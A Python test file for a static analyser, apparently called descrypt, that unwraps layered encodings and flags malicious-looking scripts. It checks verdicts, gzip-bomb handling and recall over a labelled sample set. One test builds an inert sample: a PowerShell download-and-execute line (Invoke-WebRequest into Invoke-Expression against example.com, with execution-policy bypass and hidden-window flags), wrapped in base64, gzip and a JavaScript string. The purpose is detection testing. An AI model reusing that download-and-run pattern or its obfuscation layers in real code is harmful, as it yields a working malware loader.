"""End-to-end Milestone 5 report, robustness, recall, and verdict distribution tests."""

from __future__ import annotations

import base64
import gzip
import json
from collections import Counter, defaultdict
from pathlib import Path

from descrypt.analysis import Verdict, analyze

_ROOT = Path(__file__).resolve().parent.parent
_DATASET_DIR = _ROOT / "dataset"
_MANIFEST_PATH = _DATASET_DIR / "ground_truth.json"
_MISCLASSIFIED_PATH = _ROOT / "eval" / "m5_misclassified.json"


def test_handbuilt_hard_sample_flagged_with_evidence_and_defanged_indicators() -> None:
    # Inert text combining download-and-run keywords + defense evasion + reserved domain
    inner_ps = (
        "# Harmless static pattern test\n"
        "$u = 'http://example.com/update'\n"
        "$res = Invoke-WebRequest -Uri $u\n"
        "Invoke-Expression $res.Content\n"
        "powershell.exe -ExecutionPolicy Bypass -WindowStyle Hidden -NoProfile\n"
    )
    layer1 = base64.b64encode(inner_ps.encode("utf-16le")).decode("ascii")
    ps_stub = f"powershell.exe -NoProfile -EncodedCommand {layer1}".encode("utf-8")
    layer2 = gzip.compress(ps_stub, mtime=0)
    layer3 = base64.b64encode(layer2).decode("ascii")
    layer4 = f'const payload = "{layer3}";'.encode("utf-8")

    report = analyze(layer4)
    assert report.verdict == Verdict.FLAGGED
    assert report.score >= 55
    assert any("hxxp://example[.]com/update" == ind.defanged for ind in report.indicators)
    assert len(report.techniques) >= 3
    for tech in report.techniques:
        assert len(tech.evidence_snippets) >= 1
    for reason in report.reasons:
        assert len(reason.evidence_ids) >= 1

    serialized = json.dumps(report.to_dict())
    assert "hxxp://example[.]com/update" in serialized
    assert '"do_not_render": true' in serialized


def test_robustness_bad_inputs_and_binary_files() -> None:
    assert analyze(b"").verdict == Verdict.COULD_NOT_SCAN
    assert analyze(b"\x89PNG\r\n\x1a\n\x00\x00\x00\rIHDR\xff\xfe\x01\x02\x03\x04\x05\x06").verdict == Verdict.COULD_NOT_SCAN
    assert analyze(b"A" * (5 * 1024 * 1024 + 5)).verdict == Verdict.COULD_NOT_SCAN

    bomb = gzip.compress(b"\x00" * (50 * 1024 * 1024), compresslevel=9, mtime=0)
    bomb_report = analyze(bomb)
    assert bomb_report.verdict == Verdict.COULD_NOT_SCAN


def test_dataset_indicator_recall_and_verdict_distribution() -> None:
    assert _MANIFEST_PATH.exists()
    manifest = json.loads(_MANIFEST_PATH.read_text(encoding="utf-8"))
    samples = manifest["samples"]

    # Track planted indicator recall across malicious_like by difficulty
    recall_by_tier: dict[str, list[int]] = defaultdict(lambda: [0, 0])  # [found, total]
    verdict_counts: dict[str, Counter[str]] = defaultdict(Counter)
    misclassified: list[dict] = []

    for entry in samples:
        raw = (_DATASET_DIR / entry["file_path"]).read_bytes()
        rep = analyze(raw)
        label = entry["label"]
        verdict_counts[label][rep.verdict.value] += 1

        if label == "malicious_like":
            planted = entry.get("planted_indicators", [])
            extracted_lower = " ".join(ind.value.lower() for ind in rep.indicators)
            extracted_preview = rep.final_text_preview.lower()
            found = 0
            for item in planted:
                p_low = item.lower()
                # Match as extracted indicator value or inside recovered preview for keyword indicators
                if p_low in extracted_lower or (
                    ("." not in p_low and "/" not in p_low) and p_low in extracted_preview
                ):
                    found += 1
            diff = entry["difficulty"]
            recall_by_tier[diff][0] += found
            recall_by_tier[diff][1] += len(planted)

            if rep.verdict == Verdict.SAFE:
                misclassified.append(
                    {
                        "sample_id": entry["sample_id"],
                        "label": label,
                        "difficulty": diff,
                        "verdict": rep.verdict.value,
                        "score": rep.score,
                        "stop_reason": rep.stop_reason,
                    }
                )
        elif label == "benign" and rep.verdict != Verdict.SAFE:
            misclassified.append(
                {
                    "sample_id": entry["sample_id"],
                    "label": label,
                    "difficulty": entry["difficulty"],
                    "verdict": rep.verdict.value,
                    "score": rep.score,
                    "stop_reason": rep.stop_reason,
                }
            )
        elif label == "benign_decoy" and rep.verdict != Verdict.SAFE:
            misclassified.append(
                {
                    "sample_id": entry["sample_id"],
                    "label": label,
                    "difficulty": entry["difficulty"],
                    "verdict": rep.verdict.value,
                    "score": rep.score,
                    "stop_reason": rep.stop_reason,
                }
            )

    _MISCLASSIFIED_PATH.parent.mkdir(parents=True, exist_ok=True)
    _MISCLASSIFIED_PATH.write_text(
        json.dumps(
            {"misclassified_count": len(misclassified), "items": misclassified},
            indent=2,
        )
        + "\n",
        encoding="utf-8",
    )

    print("\n=== Milestone 5 Verdict Distribution (80 dataset samples) ===")
    print(f"{'Label':<14} | {'SAFE':>5} | {'SUSPICIOUS':>10} | {'FLAGGED':>7} | {'COULD_NOT_SCAN':>14}")
    print("-" * 62)
    for lbl in ("malicious_like", "benign", "benign_decoy"):
        c = verdict_counts[lbl]
        print(
            f"{lbl:<14} | {c['SAFE']:>5} | {c['SUSPICIOUS']:>10} | "
            f"{c['FLAGGED']:>7} | {c['COULD_NOT_SCAN']:>14}"
        )

    print("\n=== Milestone 5 Planted Indicator Recall ===")
    total_found, total_planted = 0, 0
    tier_recall: dict[str, float] = {}
    for tier in ("easy", "medium", "hard"):
        f_cnt, t_cnt = recall_by_tier[tier]
        total_found += f_cnt
        total_planted += t_cnt
        rec = f_cnt / max(t_cnt, 1)
        tier_recall[tier] = rec
        print(f"{tier:<8} | {f_cnt:>3} / {t_cnt:<3} ({rec * 100:>5.1f}%)")
    overall_recall = total_found / max(total_planted, 1)
    print(f"overall  | {total_found:>3} / {total_planted:<3} ({overall_recall * 100:>5.1f}%)")

    # Safety & precision assertions:
    # - Zero benign samples should ever be FLAGGED.
    # - At most 2 benign decoys may land in SUSPICIOUS, and zero FLAGGED.
    assert verdict_counts["benign"]["FLAGGED"] == 0
    assert verdict_counts["benign_decoy"]["FLAGGED"] == 0
    assert verdict_counts["benign_decoy"]["SUSPICIOUS"] <= 2

    # Overall planted-indicator recall floor (easy ~90%+, medium ~80%+, hard ~50%+).
    assert tier_recall["easy"] >= 0.85
    assert overall_recall >= 0.70
